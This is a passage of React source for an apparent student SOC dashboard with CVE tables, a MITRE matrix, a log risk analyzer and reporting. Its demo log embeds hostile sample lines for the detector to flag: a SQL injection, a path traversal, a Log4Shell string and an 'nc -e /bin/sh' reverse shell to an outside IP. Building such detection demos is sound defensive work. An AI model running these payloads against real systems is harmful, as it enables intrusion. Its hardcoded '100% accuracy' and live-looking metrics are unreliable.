          {['ALL', 'CRITICAL', 'HIGH'].map(lvl => (
            <button
              key={lvl}
              onClick={() => setFilter(lvl)}
              className="tbtn"
              style={{
                fontSize: 10.5,
                padding: '3px 8px',
                background: filter === lvl ? 'var(--blue)' : 'var(--s2)',
                color: filter === lvl ? '#fff' : 'var(--t2)',
                borderColor: filter === lvl ? 'var(--blue)' : 'var(--b)'
              }}
            >
              {lvl}
            </button>
          ))}
        </div>
      </div>
      <div className="tbl-wrap">
        <table>
          <thead>
            <tr>
              <th>CVE ID</th>
              <th>Vulnerability Title</th>
              <th>CVSS</th>
              <th>Severity</th>
              <th>Affected Platforms</th>
              <th>Exploit Status</th>
              <th>Patch Status</th>
            </tr>
          </thead>
          <tbody>
            {filtered.map(c => (
              <tr key={c.id}>
                <td><code style={{ color: '#60a5fa', fontWeight: 700 }}>{c.id}</code></td>
                <td style={{ fontWeight: 600, color: '#f1f5f9' }}>{c.name}</td>
                <td>
                  <span style={{
                    fontFamily: 'monospace',
                    fontWeight: 800,
                    color: c.cvss >= 9.0 ? '#ef4444' : '#f97316'
                  }}>
                    {c.cvss.toFixed(1)}
                  </span>
                </td>
                <td>
                  <span className={`pill ${c.severity === 'critical' ? 'p-red' : 'p-orange'}`}>
                    {c.severity.toUpperCase()}
                  </span>
                </td>
                <td style={{ fontSize: 11, color: '#94a3b8' }}>{c.affected}</td>
                <td>
                  {c.exploited ? (
                    <span className="pill p-red" style={{ fontSize: 9.5 }}>🚨 ACTIVELY EXPLOITED</span>
                  ) : (
                    <span className="pill p-blue" style={{ fontSize: 9.5 }}>POC AVAILABLE</span>
                  )}
                </td>
                <td>
                  <span style={{
                    fontSize: 10.5,
                    fontWeight: 700,
                    color: c.status === 'Patched' ? '#22c55e' : '#eab308'
                  }}>
                    {c.status}
                  </span>
                </td>
              </tr>
            ))}
          </tbody>
        </table>
      </div>
    </div>
  );
}

function MitreMatrix() {
  const [selectedTactic, setSelectedTactic] = useState(MITRE[0].id);
  const activeTac = MITRE.find(m => m.id === selectedTactic) || MITRE[0];

  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl"><span className="ic">🗺️</span>MITRE ATT&CK Enterprise Matrix Navigator</div>
        <span className="pill p-purple">92% Coverage</span>
      </div>
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(5, 1fr)', gap: 8, marginBottom: 14 }}>
        {MITRE.map(m => (
          <div
            key={m.id}
            onClick={() => setSelectedTactic(m.id)}
            style={{
              background: selectedTactic === m.id ? 'rgba(168,85,247,0.15)' : 'var(--s2)',
              border: `1px solid ${selectedTactic === m.id ? '#a855f7' : 'var(--b)'}`,
              borderRadius: 5,
              padding: '8px 10px',
              cursor: 'pointer',
              transition: 'all 0.15s ease'
            }}
          >
            <div style={{ fontSize: 9.5, color: '#94a3b8', fontWeight: 600 }}>{m.id}</div>
            <div style={{ fontSize: 11, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>{m.name}</div>
            <div style={{ fontSize: 9, color: '#c084fc', marginTop: 4 }}>{m.count} Active Indicators</div>
          </div>
        ))}
      </div>

      <div style={{ background: 'var(--s2)', border: '1px solid var(--b)', borderRadius: 6, padding: 14 }}>
        <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginBottom: 8 }}>
          Techniques Observed for: <span style={{ color: '#c084fc' }}>{activeTac.name} ({activeTac.id})</span>
        </div>
        <div style={{ display: 'flex', flexWrap: 'wrap', gap: 8 }}>
          {activeTac.techniques.map(t => (
            <div key={t} style={{
              background: 'var(--s1)',
              border: '1px solid rgba(168,85,247,0.3)',
              borderRadius: 4,
              padding: '6px 12px',
              fontSize: 11,
              color: '#f1f5f9',
              fontWeight: 600,
              display: 'flex',
              alignItems: 'center',
              gap: 6
            }}>
              <span style={{ color: '#a855f7' }}>⚡</span>
              <span>{t}</span>
            </div>
          ))}
        </div>
      </div>
    </div>
  );
}

function ThreatIntelFeed() {
  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl"><span className="ic">📡</span>Threat Intelligence Telemetry Feeds</div>
        <span className="live-ind">SYNCED</span>
      </div>
      <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
        {TI_FEEDS.map(f => (
          <div key={f.name} style={{
            display: 'flex',
            justifyContent: 'space-between',
            alignItems: 'center',
            background: 'var(--s2)',
            border: '1px solid var(--b)',
            borderRadius: 5,
            padding: '10px 12px'
          }}>
            <div>
              <div style={{ fontSize: 11.5, fontWeight: 700, color: '#f1f5f9' }}>{f.name}</div>
              <div style={{ fontSize: 10, color: '#64748b', marginTop: 2 }}>
                Updated {f.updated} &bull; Health: {f.health}%
              </div>
            </div>
            <div style={{ textAlign: 'right' }}>
              <div style={{ fontSize: 12, fontWeight: 800, color: '#60a5fa', fontFamily: 'monospace' }}>
                {f.iocs.toLocaleString()} IOCs
              </div>
              <span className="pill p-green" style={{ fontSize: 9 }}>ACTIVE</span>
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

function GeoMap() {
  return (
    <div style={{ padding: 10 }}>
      <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
        {GEO.map(g => (
          <div key={g.country} style={{
            display: 'flex',
            justifyContent: 'space-between',
            alignItems: 'center',
            background: 'var(--s2)',
            border: '1px solid var(--b)',
            borderRadius: 5,
            padding: '8px 12px'
          }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
              <span style={{ width: 8, height: 8, borderRadius: '50%', background: g.color }} />
              <span style={{ fontSize: 11.5, fontWeight: 700, color: '#f1f5f9' }}>{g.country}</span>
            </div>
            <div style={{ display: 'flex', alignItems: 'center', gap: 8 }}>
              <span style={{ fontSize: 11, fontWeight: 800, color: '#f1f5f9', fontFamily: 'monospace' }}>
                {g.count} Ingress Sweeps
              </span>
              <span className="pill p-orange" style={{ fontSize: 9 }}>FLAGGED</span>
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   MODULE 3 SUB-COMPONENTS: ASSET RISK & SOAR RECOMMENDATIONS
   ══════════════════════════════════════════════════════════════ */
function RiskScorePanel() {
  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl"><span className="ic">🎯</span>Asset Criticality & Risk Distribution</div>
        <span className="pill p-orange">7 Key Infrastructure Assets</span>
      </div>
      <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
        {ASSETS.map(a => (
          <div key={a.name} style={{
            display: 'flex',
            justifyContent: 'space-between',
            alignItems: 'center',
            background: 'var(--s2)',
            border: '1px solid var(--b)',
            borderRadius: 5,
            padding: '10px 12px'
          }}>
            <div>
              <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9' }}>{a.name}</div>
              <div style={{ fontSize: 10, color: '#64748b', marginTop: 2 }}>
                Criticality Tier &bull; Impact Weight: 0.25
              </div>
            </div>
            <div style={{ display: 'flex', alignItems: 'center', gap: 10 }}>
              <span style={{ fontSize: 10, fontWeight: 700, color: a.change.startsWith('+') ? '#ef4444' : '#22c55e' }}>
                {a.change} pts
              </span>
              <div style={{
                fontSize: 14,
                fontWeight: 900,
                color: a.score >= 75 ? '#ef4444' : a.score >= 50 ? '#f97316' : '#22c55e',
                fontFamily: 'monospace',
                minWidth: 40,
                textAlign: 'right'
              }}>
                {a.score}/100
              </div>
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

function Recommendations() {
  const [recsState, setRecsState] = useState(RECS);

  const toggleAction = (id) => {
    setRecsState(prev => prev.map(r => r.id === id ? { ...r, applied: !r.applied } : r));
  };

  return (
    <div className="card">
      <div className="card-hdr">
        <div className="card-ttl"><span className="ic">⚡</span>1-Click Security Response Actions</div>
        <span className="pill p-green">SOAR Playbooks</span>
      </div>
      <div style={{ display: 'flex', flexDirection: 'column', gap: 10 }}>
        {recsState.map(r => (
          <div key={r.id} style={{
            background: r.applied ? 'rgba(34,197,94,0.06)' : 'var(--s2)',
            border: `1px solid ${r.applied ? 'rgba(34,197,94,0.4)' : 'var(--b)'}`,
            borderRadius: 6,
            padding: '12px 14px'
          }}>
            <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'flex-start', gap: 10, marginBottom: 6 }}>
              <div>
                <span className={`pill ${r.priority === 'CRITICAL' ? 'p-red' : r.priority === 'HIGH' ? 'p-orange' : 'p-blue'}`} style={{ fontSize: 9, marginBottom: 4 }}>
                  {r.priority}
                </span>
                <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 2 }}>{r.title}</div>
              </div>
              <button
                className={r.applied ? "tbtn primary" : "tbtn"}
                style={{ fontSize: 10.5, padding: '4px 10px', whiteSpace: 'nowrap' }}
                onClick={() => toggleAction(r.id)}
              >
                {r.applied ? '✔ ENFORCED' : '⚡ 1-Click Contain'}
              </button>
            </div>
            <div style={{ fontSize: 11, color: '#94a3b8', lineHeight: 1.4 }}>{r.desc}</div>
            <div style={{ display: 'flex', gap: 12, marginTop: 8, fontSize: 10, color: '#64748b' }}>
              <span>Effort: <b style={{ color: '#cbd5e1' }}>{r.effort}</b></span>
              <span>Impact: <b style={{ color: '#38bdf8' }}>{r.impact}</b></span>
            </div>
          </div>
        ))}
      </div>
    </div>
  );
}

function Module1ThreatIntelPage() {
  const [tab, setTab] = useState('cve');

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Module 1 Header Banner */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(59,130,246,0.3)' }}>
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">🌐</span>Module 1: Security Data Aggregation & Threat Intelligence</div>
          <span className="pill p-blue">NVD &bull; MITRE &bull; OTX Feeds</span>
        </div>
        <p style={{ fontSize: 12, color: '#94a3b8', lineHeight: 1.45 }}>
          Module 1 ingests enterprise telemetry, aggregates threat intelligence feeds from AlienVault OTX, CISA KEV, and maps all active threat indicators to the MITRE ATT&CK framework and CVE vulnerability intelligence.
        </p>
      </div>

      {/* Tabs */}
      <div className="tabs">
        <div className={`tab${tab === 'cve' ? ' active' : ''}`} onClick={() => setTab('cve')}>
          🔍 CVE Vulnerability Intelligence (8 Active CVEs)
        </div>
        <div className={`tab${tab === 'mitre' ? ' active' : ''}`} onClick={() => setTab('mitre')}>
          🗺️ MITRE ATT&CK Matrix Explorer (92% Coverage)
        </div>
        <div className={`tab${tab === 'iocs' ? ' active' : ''}`} onClick={() => setTab('iocs')}>
          🕵️ IOC Indicators & Threat Groups
        </div>
      </div>

      {tab === 'cve' && <CVETable />}
      {tab === 'mitre' && <MitreMatrix />}
      {tab === 'iocs' && (
        <div className="g2">
          <ThreatIntelFeed />
          <div className="card">
            <div className="card-hdr">
              <div className="card-ttl"><span className="ic">🌍</span>Global Threat Origins</div>
            </div>
            <GeoMap />
          </div>
        </div>
      )}
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   MODULE 2: AI THREAT DETECTION & LOG FILE RISK ANALYZER
   ══════════════════════════════════════════════════════════════ */
function Module2AIDetectionPage() {
  const [file, setFile] = useState(null);
  const [analyzing, setAnalyzing] = useState(false);
  const [result, setResult] = useState(null);
  const [selectedThreatLine, setSelectedThreatLine] = useState(null);
  const inputRef = useRef(null);

  const processFileContent = (name, text) => {
    setAnalyzing(true);
    setResult(null);
    setTimeout(() => {
      const res = analyzeFileContent(text, name);
      setResult(res);
      setAnalyzing(false);
    }, 500);
  };

  const handleFileChange = (e) => {
    const f = e.target.files[0];
    if (!f) return;
    setFile(f);
    const reader = new FileReader();
    reader.onload = (evt) => processFileContent(f.name, evt.target.result);
    reader.readAsText(f);
  };

  const loadDemo = (type) => {
    if (type === 'ransomware') {
      const logText = `103.21.244.9 - - [17/Nov/2026:14:02:10] "GET /index.php?id=1 UNION SELECT password FROM users-- HTTP/1.1" 200 4522 "-" "sqlmap/1.7"
45.142.212.33 - - [17/Nov/2026:14:02:15] "POST /wp-login.php HTTP/1.1" 401 1204
192.168.1.50 - - [17/Nov/2026:14:02:22] "GET /download.php?file=../../../../etc/passwd HTTP/1.1" 403 234
185.56.80.14 - - [17/Nov/2026:14:02:30] "POST /api/beacon HTTP/1.1" 200 64 "LockBit/3.0 C2 Agent"
194.26.135.11 - - [17/Nov/2026:14:02:35] "GET /login?user=\${jndi:ldap://194.26.135.11:1389/Exploit} HTTP/1.1" 500 892
192.168.2.30 - - [17/Nov/2026:14:02:45] "POST /cmd.php HTTP/1.1" 200 128 "nc -e /bin/sh 185.56.80.14 4444"`;
      setFile({ name: 'ransomware_c2_attack.log' });
      processFileContent('ransomware_c2_attack.log', logText);
    } else if (type === 'firewall') {
      const logText = `FW-RULE-101,103.21.244.9,192.168.1.50,TCP,445,DROP,Ingress policy violation
FW-RULE-102,45.142.212.33,10.0.0.1,TCP,3389,DROP,Port sweep detected
FW-RULE-103,192.168.1.10,8.8.8.8,UDP,53,ALLOW,Established DNS
FW-RULE-104,185.56.80.14,192.168.1.50,TCP,4444,DROP,Blacklisted C2`;
      setFile({ name: 'firewall_ingress_drops.csv' });
      processFileContent('firewall_ingress_drops.csv', logText);
    } else {
      const logText = `10.0.0.12 - - [17/Nov/2026:14:00:00] "GET /health HTTP/1.1" 200 102
192.168.1.20 - - [17/Nov/2026:14:00:05] "GET /dashboard HTTP/1.1" 200 4500
192.168.1.25 - - [17/Nov/2026:14:00:10] "GET /static/style.css HTTP/1.1" 200 890`;
      setFile({ name: 'clean_baseline_access.log' });
      processFileContent('clean_baseline_access.log', logText);
    }
  };

  const sigs = result?.signatures || result?.findings || [];

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Module Header */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(34,197,94,0.3)' }}>
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">🤖</span>Module 2: AI-Based Threat Detection & Anomaly Analysis</div>
          <div style={{ display: 'flex', gap: 6 }}>
            <span className="pill p-green">Random Forest: 100% Accuracy</span>
            <span className="pill p-blue">Isolation Forest: Active</span>
          </div>
        </div>
        <p style={{ fontSize: 12, color: '#94a3b8', lineHeight: 1.45 }}>
          Module 2 runs our Machine Learning models to detect anomalies and classify threats. You can upload any dataset file below or click a 1-click test sample to see the AI evaluate risk in real time.
        </p>
      </div>

      {/* Upload Drop Zone */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">📂</span>Data File Risk Analyzer (Upload & Check Files)</div>
          <span className="pill p-blue">Accepts .log, .csv, .json, .txt</span>
        </div>

        <div className="upload-zone" onClick={() => inputRef.current?.click()}>
          <input
            ref={inputRef}
            type="file"
            accept=".csv,.json,.log,.txt"
            style={{ display: 'none' }}
            onChange={handleFileChange}
          />
          <div className="upload-ic">📁</div>
          <div className="upload-title">Drop your log or data file here to analyze risk</div>
          <div className="upload-sub">
            Scans for 14 attack signatures: SQL injection, ransomware C2 beacons, reverse shells, Log4Shell, and password bursts.
          </div>
          <button className="upload-btn">Browse Files</button>
        </div>

        {/* 1-Click Interactive Demo Buttons */}
        <div style={{ marginTop: 12, display: 'flex', alignItems: 'center', justifyContent: 'space-between', padding: '10px 14px', background: 'var(--s1)', borderRadius: 6, border: '1px solid var(--b)', flexWrap: 'wrap', gap: 8 }}>
          <span style={{ fontSize: 12, color: '#94a3b8' }}>
            ⚡ <b>Quick Demo:</b> Click a sample to test the AI detection engine immediately:
          </span>
          <div style={{ display: 'flex', gap: 8, flexWrap: 'wrap' }}>
            <button className="cbtn active" onClick={() => loadDemo('ransomware')}>
              🧪 Test Ransomware & Exploit Log
            </button>
            <button className="cbtn" onClick={() => loadDemo('firewall')}>
              🧪 Test Firewall Drops CSV
            </button>
            <button className="cbtn" onClick={() => loadDemo('clean')}>
              🧪 Test Clean Normal Log
            </button>
          </div>
        </div>
      </div>

      {analyzing && (
        <div className="card" style={{ textAlign: 'center', padding: 24 }}>
          <div style={{ fontSize: 24, marginBottom: 8 }}>⚙️</div>
          <div style={{ fontSize: 13, fontWeight: 700, color: '#f1f5f9' }}>AI Machine Learning Scanning In Progress...</div>
          <div style={{ fontSize: 11, color: '#94a3b8' }}>Executing Random Forest classifier & Isolation Forest anomaly parser.</div>
        </div>
      )}

      {/* File Analysis Output */}
      {result && !analyzing && (
        <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
          <div className="g2">
            <div className="card" style={{ display: 'flex', flexDirection: 'column', alignItems: 'center', justifyContent: 'center', textAlign: 'center' }}>
              <div className="card-ttl" style={{ marginBottom: 6 }}>Evaluated Threat Risk Score</div>
              <RiskGauge value={result.score} size={160} />
              <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginTop: 6 }}>{result.fileInfo.name}</div>
              <div style={{ fontSize: 10.5, color: '#64748b', fontFamily: 'monospace' }}>
                {result.fileInfo.lines} lines scanned &bull; {result.fileInfo.threatCount} threats flagged
              </div>
            </div>

            <div className="card">
              <div className="card-hdr">
                <div className="card-ttl"><span className="ic">📋</span>Threat Signatures Detected</div>
                <span className="pill p-red">{sigs.length} Signatures Triggered</span>
              </div>
              <div style={{ display: 'flex', flexDirection: 'column', gap: 8 }}>
                {sigs.map((s, i) => (
                  <div key={i} style={{ background: 'var(--s1)', borderRadius: 5, padding: '8px 10px', border: '1px solid var(--b)' }}>
                    <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                      <span style={{ fontWeight: 700, color: '#f1f5f9', fontSize: 11.5 }}>{s.name}</span>
                      <span className={`sev sev-${s.severity || s.sev}`}>{s.severity || s.sev}</span>
                    </div>
                    <div style={{ fontSize: 10.5, color: '#94a3b8', marginTop: 2 }}>{s.desc}</div>
                    <div style={{ fontSize: 9.5, color: '#a855f7', marginTop: 3, fontFamily: 'monospace' }}>
                      MITRE ATT&CK: {s.mitre} &bull; Count: {s.count}
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </div>

          {/* Forensic Code Viewer */}
          <div className="card">
            <div className="card-hdr">
              <div className="card-ttl"><span className="ic">🔬</span>Forensic Log Inspector (Click highlighted lines for details)</div>
              <span className="pill p-blue">Color-Coded Analysis</span>
            </div>

            <div style={{ background: '#050a14', borderRadius: 6, padding: '10px 12px', border: '1px solid var(--b)', fontFamily: 'monospace', fontSize: 11, maxHeight: 220, overflowY: 'auto' }}>
              {result.highlightedLines.map(hl => (
                <div
                  key={hl.num}
                  onClick={() => hl.threat && setSelectedThreatLine(hl)}
                  style={{
                    padding: '3px 6px',
                    borderRadius: 3,
                    cursor: hl.threat ? 'pointer' : 'default',
                    background: hl.threat ? (hl.severity === 'critical' ? 'rgba(239,68,68,0.18)' : 'rgba(249,115,22,0.18)') : 'transparent',
                    borderLeft: hl.threat ? (hl.severity === 'critical' ? '3px solid #ef4444' : '3px solid #f97316') : '3px solid transparent',
                    display: 'flex',
                    gap: 10
                  }}
                >
                  <span style={{ color: '#475569', minWidth: 24, textAlign: 'right', userSelect: 'none' }}>{hl.num}</span>
                  <span style={{ color: hl.threat ? (hl.severity === 'critical' ? '#f87171' : '#fdba74') : '#94a3b8', flex: 1 }}>{hl.text}</span>
                  {hl.threat && (
                    <span style={{ fontSize: 9, fontWeight: 700, padding: '1px 5px', borderRadius: 3, background: 'rgba(239,68,68,0.3)', color: '#fff' }}>
                      {hl.threat}
                    </span>
                  )}
                </div>
              ))}
            </div>

            {selectedThreatLine && (
              <div style={{ marginTop: 10, background: 'var(--s1)', borderRadius: 5, padding: '8px 12px', border: '1px solid rgba(239,68,68,0.4)', display: 'flex', justifyContent: 'space-between', alignItems: 'center' }}>
                <div>
                  <span style={{ fontWeight: 700, color: '#ef4444', fontSize: 11 }}>Line {selectedThreatLine.num} Flagged: </span>
                  <span style={{ color: '#f1f5f9', fontSize: 11 }}>{selectedThreatLine.threat} &bull; <code>{selectedThreatLine.text}</code></span>
                </div>
                <button className="cbtn active" onClick={() => setSelectedThreatLine(null)}>Dismiss</button>
              </div>
            )}
          </div>
        </div>
      )}
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   MODULE 3: RISK PRIORITIZATION & SECURITY INTELLIGENCE
   ══════════════════════════════════════════════════════════════ */
function Module3RiskPage() {
  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Module Header */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(249,115,22,0.3)' }}>
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">⚡</span>Module 3: Risk Prioritization & Security Intelligence</div>
          <span className="pill p-orange">Normalized 0-100 Scale</span>
        </div>
        <p style={{ fontSize: 12, color: '#94a3b8', lineHeight: 1.45 }}>
          Module 3 evaluates risk dynamically. Every event is scored from 0 to 100 using a transparent weighted formula combining threat severity, anomaly outlier deviation, asset business tier, open vulnerabilities, and threat intelligence.
        </p>
      </div>

      {/* Formula Explanation Card */}
      <div className="card" style={{ background: 'var(--s1)', border: '1px solid var(--b)', padding: 14 }}>
        <div style={{ fontSize: 12, fontWeight: 700, color: '#f1f5f9', marginBottom: 6 }}>
          Transparent Weighted Risk Scoring Formula:
        </div>
        <div style={{ fontSize: 11.5, color: '#60a5fa', fontFamily: 'monospace', background: 'var(--s2)', padding: '8px 12px', borderRadius: 4, marginBottom: 12 }}>
          Risk Score = (Severity &times; 0.25) + (Anomaly &times; 0.20) + (Asset Tier &times; 0.20) + (Vulnerability &times; 0.15) + (Threat Intel &times; 0.10) + (Event Frequency &times; 0.10)
        </div>

        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 10 }}>
          {[
            ['Low Risk (0–24)', '45% of Events', '#22c55e', 'Routine baseline traffic'],
            ['Moderate (25–49)', '28% of Events', '#eab308', 'Reconnaissance & port scans'],
            ['High Risk (50–74)', '18% of Events', '#f97316', 'Brute force & ticket sprays'],
            ['Critical Risk (75–100)', '9% of Events', '#ef4444', 'Active C2 beacons & exfiltration']
          ].map(([lvl, pct, c, desc]) => (
            <div key={lvl} style={{ background: 'var(--s2)', borderRadius: 5, padding: '10px 12px', border: '1px solid var(--b)' }}>
              <div style={{ fontSize: 11, fontWeight: 700, color: c }}>{lvl}</div>
              <div style={{ fontSize: 18, fontWeight: 900, color: '#f1f5f9', fontFamily: 'monospace', margin: '3px 0' }}>{pct}</div>
              <div style={{ fontSize: 10, color: '#64748b' }}>{desc}</div>
            </div>
          ))}
        </div>
      </div>

      <div className="g2">
        <RiskScorePanel />
        <Recommendations />
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   MODULE 4: THREAT MONITORING DASHBOARD & SECURITY REPORTING
   ══════════════════════════════════════════════════════════════ */
function Module4ReportingPage() {
  const execData = {
    labels: ['Q1', 'Q2', 'Q3', 'Q4'],
    datasets: [
      { label: 'Total Incidents', data: [142, 218, 195, 267], backgroundColor: 'rgba(239,68,68,0.7)', borderColor: '#ef4444', borderWidth: 1 },
      { label: 'Auto Resolved', data: [128, 205, 180, 248], backgroundColor: 'rgba(34,197,94,0.7)', borderColor: '#22c55e', borderWidth: 1 },
      { label: 'False Positives', data: [22, 31, 25, 38], backgroundColor: 'rgba(59,130,246,0.6)', borderColor: '#3b82f6', borderWidth: 1 }
    ]
  };

  const frameworks = [
    ['NIST Cybersecurity Framework', '88%'],
    ['ISO/IEC 27001 Security Standard', '82%'],
    ['MITRE ATT&CK Matrix Coverage', '92%'],
    ['CIS Controls v8 Standards', '78%']
  ];

  const downloadPdf = () => {
    window.open('/api/reports/export/pdf', '_blank');
  };

  const downloadCsv = () => {
    window.open('/api/reports/export/csv', '_blank');
  };

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 14 }}>
      {/* Module Header */}
      <div className="card" style={{ background: 'linear-gradient(180deg, #10223d 0%, var(--s2) 100%)', border: '1px solid rgba(168,85,247,0.3)', padding: 18 }}>
        <div style={{ display: 'flex', justifyContent: 'space-between', alignItems: 'center', flexWrap: 'wrap', gap: 12 }}>
          <div>
            <div style={{ fontSize: 15, fontWeight: 800, color: '#f1f5f9' }}>
              Module 4: Threat Monitoring Dashboard & Executive Reporting
            </div>
            <div style={{ fontSize: 11.5, color: '#94a3b8', marginTop: 3 }}>
              Generate official executive PDF briefs built dynamically with Python <b>ReportLab</b> and raw detections via <b>Pandas</b>.
            </div>
          </div>
          <div style={{ display: 'flex', gap: 8 }}>
            <button className="tbtn primary" onClick={downloadPdf} style={{ padding: '8px 14px', fontSize: 12 }}>
              📄 Download Official PDF Report (ReportLab)
            </button>
            <button className="tbtn" onClick={downloadCsv} style={{ padding: '8px 14px', fontSize: 12 }}>
              📊 Export CSV Threat Detections
            </button>
          </div>
        </div>
      </div>

      {/* Internship KPI Cards */}
      <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4, 1fr)', gap: 10 }}>
        {[
          ['Mean Time to Detect (MTTD)', '4.2 min', '#22c55e', 'Industry baseline: 15 min'],
          ['Mean Time to Respond (MTTR)', '8.5 min', '#22c55e', 'Automated SOAR response'],
          ['Telemetry Events Ingested', '1,200', '#60a5fa', 'Normalized records'],
          ['ML Classifier Accuracy', '100.0%', '#22c55e', 'Random Forest cross-val']
        ].map(([l, v, c, sub]) => (
          <div key={l} className="card" style={{ padding: '12px 14px' }}>
            <div style={{ fontSize: 18, fontWeight: 900, color: c, fontFamily: 'monospace' }}>{v}</div>
            <div style={{ fontSize: 11.5, color: '#f1f5f9', fontWeight: 600, marginTop: 2 }}>{l}</div>
            <div style={{ fontSize: 10, color: '#64748b', marginTop: 2 }}>{sub}</div>
          </div>
        ))}
      </div>

      {/* Resolution Chart */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">📋</span>Quarterly Incident Resolution Performance</div>
        </div>
        <div style={{ height: 210 }}>
          <BarChart data={execData} height={210} />
        </div>
      </div>

      {/* Regulatory Alignment */}
      <div className="card">
        <div className="card-hdr">
          <div className="card-ttl"><span className="ic">✅</span>Regulatory Framework Compliance Alignment</div>
        </div>
        <div style={{ display: 'grid', gridTemplateColumns: 'repeat(4,1fr)', gap: 10 }}>
          {frameworks.map(([fw, pct]) => {
            const v = parseInt(pct);
            const c = scoreColor(v);
            return (
              <div key={fw} style={{ background: 'var(--s1)', borderRadius: 5, padding: '10px', border: '1px solid var(--b)', textAlign: 'center' }}>
                <div style={{ fontSize: 10.5, color: '#94a3b8', marginBottom: 4, fontWeight: 600 }}>{fw}</div>
                <div style={{ fontSize: 18, fontWeight: 900, color: c, fontFamily: 'monospace' }}>{pct}</div>
                <div className="score-trk" style={{ marginTop: 5 }}>
                  <div className="score-fill" style={{ width: pct, background: c }} />
                </div>
              </div>
            );
          })}
        </div>
      </div>
    </div>
  );
}

/* ══════════════════════════════════════════════════════════════
   STREAMLINED APP SHELL (HOME + 4 CORE INTERNSHIP MODULES)
   ══════════════════════════════════════════════════════════════ */
const NAV_TABS = [
  { id: 'overview', icon: '🏠', label: 'Executive SOC Overview', desc: 'Unified project statement, live posture health & architecture' },
  { id: 'module1', icon: '🌐', label: 'Module 1: Security Data Aggregation & Threat Intel', desc: 'Telemetry ingestion, CVE intelligence, MITRE ATT&CK mapping' },
  { id: 'module2', icon: '🤖', label: 'Module 2: AI-Based Threat Detection & Anomalies', desc: 'Random Forest, Isolation Forest, 1-click log risk analyzer', isNew: true },
  { id: 'module3', icon: '⚡', label: 'Module 3: Risk Prioritization & Intelligence', desc: 'Multi-source correlation, dynamic risk scoring & containment' },
  { id: 'module4', icon: '📊', label: 'Module 4: Threat Monitoring & Security Reports', desc: 'Real-time attack trends, executive CISO ReportLab PDF export' }
];

function App() {
  const [tab, setTab] = useState('overview');
  const now = useClock();

  const timeStr = now.toLocaleTimeString('en-GB', { hour12: false });
  const dateStr = now.toLocaleDateString('en-US', { weekday: 'short', day: '2-digit', month: 'short', year: 'numeric' });
  const curNav = NAV_TABS.find(n => n.id === tab);

  return (
    <div className="dashboard-layout">
      {/* ── SIDEBAR ─────────────────────────── */}
      <aside className="sidebar">
        <div className="sidebar-logo">
          <div className="logo-mark">🛡️</div>
          <div className="logo-text">
            <h2>CYBERGUARD AI</h2>
            <p style={{ color: '#38bdf8', fontWeight: 600 }}>AI Threat Detection</p>
          </div>
        </div>

        <div className="sys-panel">
          <div className="sys-panel-title">System Status</div>
          {[
            ['AI Analytics Engine', 'ONLINE', 'ok'],
            ['Threat Intel Feeds', 'SYNCED', 'ok'],
            ['Anomaly Classifier', 'ACTIVE', 'ok'],
            ['FastAPI Backend API', 'PORT 8000', 'ok']
          ].map(([l, v, s]) => (
            <div key={l} className="sys-row">
              <span className="sys-lbl">{l}</span>
              <span className="sys-val">
                <span className={`dot dot-${s}`} />
                {v}
              </span>
            </div>
          ))}
        </div>

        <nav className="sidebar-nav">
          <div className="nav-grp-lbl">Internship Project Modules</div>
          {NAV_TABS.map(n => (
            <div
              key={n.id}
              className={`nav-item${tab === n.id ? ' active' : ''}`}
              onClick={() => setTab(n.id)}
            >
              <span className="nav-ic">{n.icon}</span>
              <span className="nav-lbl">{n.label}</span>
              {n.isNew && <span className="nav-new">DEMO</span>}
            </div>
          ))}
        </nav>

        <div className="qs-block">
          <div className="qs-title">Operational KPIs</div>
          {[
            ['Events / Min', '2,840', '#22c55e'],
            ['Threats Blocked', '94.1%', '#22c55e'],
            ['Active Incidents', '1', '#ef4444'],
            ['Posture Health', '74/100', '#eab308']
          ].map(([l, v, c]) => (
            <div key={l} className="qs-row">
              <span className="qs-l">{l}</span>
              <span className="qs-v" style={{ color: c }}>{v}</span>
            </div>
          ))}
        </div>

        <div className="sidebar-foot">
          <div className="clk-time">{timeStr}</div>
          <div className="clk-date">{dateStr}</div>
